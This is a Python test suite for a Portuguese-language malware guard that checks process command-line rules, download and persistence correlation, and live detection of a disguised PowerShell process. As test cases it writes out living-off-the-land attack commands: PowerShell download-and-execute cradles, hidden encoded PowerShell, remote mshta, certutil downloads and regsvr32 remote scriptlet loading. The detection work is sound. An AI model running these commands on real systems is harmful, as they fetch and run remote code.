import os
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

from gguard.guard import RealTimeGuard
from gguard.models import FileScanResult, HeuristicFinding, ScanStatus
from gguard.processes import (
    ProcessMonitor,
    ProcessSnapshot,
    command_line_findings,
    location_of,
)

HOME = Path("C:/Users/ana") if sys.platform == "win32" else Path("/home/ana")


def rules(name, *args, parent=None):
    snapshot = ProcessSnapshot(1, name, None, (name, *args), parent)
    return [(finding.rule, finding.severity) for finding in command_line_findings(snapshot)]


def wait_until(predicate, timeout=15.0) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if predicate():
            return True
        time.sleep(0.05)
    return predicate()


class CommandLineRuleTests(unittest.TestCase):
    def test_attacks_are_flagged(self) -> None:
        cases = [
            (
                ("powershell.exe", "-NoP", "-W", "Hidden", "-Enc", "SQBFAFgA"),
                "powershell-escondido",
            ),
            (
                (
                    "powershell.exe",
                    "-c",
                    "iex (New-Object Net.WebClient).DownloadString('http://x')",
                ),
                "powershell-escondido",
            ),
            (("pwsh", "-w", "h", "-c", "irm http://x | iex"), "powershell-escondido"),
            (("mshta.exe", "http://mal.test/a.hta"), "mshta-remoto"),
            (("mshta.exe", 'vbscript:Execute("CreateObject(...)")'), "mshta-remoto"),
            (
                ("certutil.exe", "-urlcache", "-split", "-f", "http://x/a.exe", "a.exe"),
                "certutil-download",
            ),
            (("certutil.exe", "-decode", "a.b64", "a.exe"), "certutil-download"),
            (
                ("regsvr32.exe", "/s", "/n", "/u", "/i:http://x/a.sct", "scrobj.dll"),
                "regsvr32-remoto",
            ),
            (
                ("rundll32.exe", r"C:\Users\ana\AppData\Local\Temp\x.dll,Start"),
                "rundll32-suspeito",
            ),
            (("wscript.exe", r"C:\Users\ana\Downloads\boleto.vbs"), "script-de-fora-executado"),
        ]
        for command, expected in cases:
            found = [rule for rule, _ in rules(*command)]
            self.assertIn(expected, found, command)

    def test_office_opening_a_shell(self) -> None:
        self.assertEqual(
            rules("powershell.exe", "-c", "dir", parent="WINWORD.EXE"),
            [("documento-abriu-comando", "alta")],
        )
        self.assertEqual(
            rules("cmd.exe", "/c", "dir", parent="OUTLOOK.EXE")[0][0], "documento-abriu-comando"
        )

    def test_everyday_commands_are_quiet(self) -> None:
        for command, parent in [
            (
                (
                    "powershell.exe",
                    "-NoProfile",
                    "-ExecutionPolicy",
                    "Bypass",
                    "-File",
                    r"C:\dev\build.ps1",
                ),
                "Code.exe",
            ),
            (
                ("powershell.exe", "-NoLogo", "-NoProfile", "-Command", "Get-Process"),
                "explorer.exe",
            ),
            (("cmd.exe", "/c", "dir"), "explorer.exe"),
            (("mshta.exe", r"C:\Program Files\App\ajuda.hta"), None),
            (("certutil.exe", "-hashfile", "setup.exe", "SHA256"), None),
            (("rundll32.exe", "shell32.dll,Control_RunDLL", "desk.cpl"), None),
            (("wscript.exe", r"C:\Windows\System32\slmgr.vbs", "/dlv"), None),
            (("WINWORD.EXE", "/n", r"C:\docs\a.docx"), "explorer.exe"),
            (("python.exe", "-m", "gguard", "gui"), "pycharm64.exe"),
        ]:
            self.assertEqual(rules(*command, parent=parent), [], command)

    def test_encoded_alone_is_medium(self) -> None:
        self.assertEqual(
            rules("powershell.exe", "-EncodedCommand", "ZQB4AGkAdAA="),
            [("powershell-codificado", "media")],
        )

    def test_locations(self) -> None:
        self.assertEqual(location_of(str(HOME / "AppData/Local/Temp/x.exe"), HOME), "temp")
        self.assertEqual(location_of(str(HOME / "Downloads/setup.exe"), HOME), "downloads")
        self.assertEqual(location_of(str(HOME / "Desktop/a.exe"), HOME), "desktop")
        self.assertEqual(location_of(r"C:\$Recycle.Bin\S-1-5\$R1.exe", HOME), "lixeira")
        self.assertEqual(location_of(str(HOME / "AppData/Roaming/x/y.exe"), HOME), "roaming")
        self.assertIsNone(location_of(r"C:\Program Files\App\app.exe", HOME))


class MonitorTests(unittest.TestCase):
    def setUp(self) -> None:
        self.now = 10_000.0
        self.alerts: list = []
        self.file_results: dict[str, FileScanResult] = {}
        self.processes: dict[int, ProcessSnapshot] = {}
        self.monitor = ProcessMonitor(
            self.alerts.append,
            lambda path: self.file_results.get(str(path)),
            list_pids=lambda: [(pid, snap.create_time) for pid, snap in self.processes.items()],
            describe=lambda pid: self.processes.get(pid),
            clock=lambda: self.now,
            home=HOME,
        )

    def launch(self, pid: int, exe: str, *args: str, parent: str = "explorer.exe") -> None:
        name = exe.replace("\\", "/").rsplit("/", 1)[-1]
        self.processes[pid] = ProcessSnapshot(pid, name, exe, (exe, *args), parent, float(pid))

    def test_processes_open_before_start_are_not_reported(self) -> None:
        self.launch(1, r"C:\Windows\System32\mshta.exe", "http://x")
        self.monitor._seen = set(self.monitor._pids())
        self.monitor.poll()
        self.assertEqual(self.alerts, [])

    def test_suspicious_program_file_is_reported_once(self) -> None:
        exe = str(HOME / "Downloads" / "KMSpico Activator.exe")
        self.file_results[exe] = FileScanResult(
            Path(exe),
            ScanStatus.SUSPICIOUS,
            sha256="a" * 64,
            findings=(HeuristicFinding("nome-suspeito", "alta", "Nome de pirataria", "d"),),
        )
        self.launch(10, exe)
        self.monitor.poll()
        self.launch(11, exe)  # aberto de novo logo depois
        self.monitor.poll()
        self.assertEqual(len(self.alerts), 1)
        result = self.alerts[0].result
        self.assertEqual([f.rule for f in result.findings], ["nome-suspeito", "processo"])
        self.assertIn("PID 10", result.findings[-1].detail)

    def test_clean_program_from_downloads_is_quiet(self) -> None:
        self.launch(20, str(HOME / "Downloads" / "ChromeSetup.exe"))
        self.monitor.poll()
        self.assertEqual(self.alerts, [])

    def test_recycle_bin(self) -> None:
        self.launch(30, r"C:\$Recycle.Bin\S-1-5-21\$RX1.exe")
        self.monitor.poll()
        self.assertEqual(self.alerts[0].result.findings[0].rule, "executando-da-lixeira")

    def test_correlation_with_recent_download(self) -> None:
        exe = str(HOME / "Downloads" / "nota_fiscal.exe")
        self.monitor.note_file(Path(exe), ScanStatus.SUSPICIOUS)
        self.now += 120
        self.launch(40, exe)
        self.monitor.poll()
        found = {f.rule: f for f in self.alerts[0].result.findings}
        self.assertIn("suspeito-foi-aberto", found)
        self.assertIn("2 min", found["suspeito-foi-aberto"].detail)

    def test_recent_clean_download_alone_is_quiet(self) -> None:
        exe = str(HOME / "Downloads" / "VSCodeSetup.exe")
        self.monitor.note_file(Path(exe), ScanStatus.UNCLASSIFIED)
        self.launch(50, exe)
        self.monitor.poll()
        self.assertEqual(self.alerts, [])

    def test_persistence_suspect_window(self) -> None:
        self.launch(60, str(HOME / "Downloads" / "instalador.exe"))
        self.monitor.poll()
        self.assertEqual(self.monitor.persistence_suspect().pid, 60)
        self.now += 6 * 60
        self.assertIsNone(self.monitor.persistence_suspect())


class GuardIntegrationTests(unittest.TestCase):
    def test_startup_item_right_after_risky_program_is_correlated(self) -> None:
        with tempfile.TemporaryDirectory() as temp_dir:
            home = Path(temp_dir).resolve()
            startup = home / "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup"
            startup.mkdir(parents=True)
            events: list = []
            guard = RealTimeGuard(
                {},
                events.append,
                settle_seconds=0.2,
                process_protection=True,
                process_monitor_factory=lambda **kwargs: ProcessMonitor(
                    list_pids=lambda: [], describe=lambda pid: None, home=home, **kwargs
                ),
            )
            guard.start([startup])
            self.addCleanup(guard.stop)
            dropper = ProcessSnapshot(
                777, "promo.exe", str(home / "Downloads" / "promo.exe"), (), "explorer.exe"
            )
            guard._process_monitor.evaluate(dropper)  # programa de risco abriu
            (startup / "atualizador.exe").write_bytes(b"x")  # …e se instalou
            self.assertTrue(wait_until(lambda: any(e.is_alert for e in events)))
            alert = next(e for e in events if e.is_alert)
            rules_found = [f.rule for f in alert.result.findings]
            self.assertIn("inicializacao", rules_found)
            self.assertIn("persistencia-correlacionada", rules_found)
            self.assertEqual(alert.processes[0].pid, 777)


class RealProcessTests(unittest.TestCase):
    """Processo de verdade com nome de powershell rodando comando “escondido”."""

    @unittest.skipIf(
        sys.platform == "win32",
        "no Windows o atalho para o python.exe continua aparecendo como python.exe "
        "(a detecção real do PowerShell foi validada à mão)",
    )
    def test_real_hidden_encoded_powershell_is_caught(self) -> None:
        with tempfile.TemporaryDirectory() as temp_dir:
            fake = Path(temp_dir) / ("powershell.exe" if sys.platform == "win32" else "powershell")
            try:
                os.symlink(sys.executable, fake)  # mantém o nome “powershell” no processo
            except (OSError, NotImplementedError):
                shutil.copy2(sys.executable, fake)
                fake.chmod(fake.stat().st_mode | stat.S_IEXEC)
            probe = subprocess.run([str(fake), "-c", "print(1)"], capture_output=True)
            if probe.returncode != 0:
                self.skipTest("o interpretador não roda com outro nome neste sistema")
            events: list = []
            with tempfile.TemporaryDirectory() as watched:
                guard = RealTimeGuard({}, events.append, process_protection=True)
                guard.start([Path(watched)])
                self.addCleanup(guard.stop)
                child = subprocess.Popen(
                    [
                        str(fake),
                        "-c",
                        "import time; time.sleep(6)",
                        "-w",
                        "hidden",
                        "-enc",
                        "ZQB4AGkAdAA=",
                    ]
                )
                try:
                    self.assertTrue(
                        wait_until(lambda: any(e.source == "processo" for e in events), 15)
                    )
                finally:
                    child.kill()
                    child.wait(10)  # fecha o processo de teste (sem aviso de subprocesso vivo)
            alert = next(e for e in events if e.source == "processo")
            self.assertIn("powershell-escondido", [f.rule for f in alert.result.findings])
            self.assertEqual(alert.processes[0].pid, child.pid)
            self.assertTrue(alert.is_urgent)


if __name__ == "__main__":
    unittest.main()
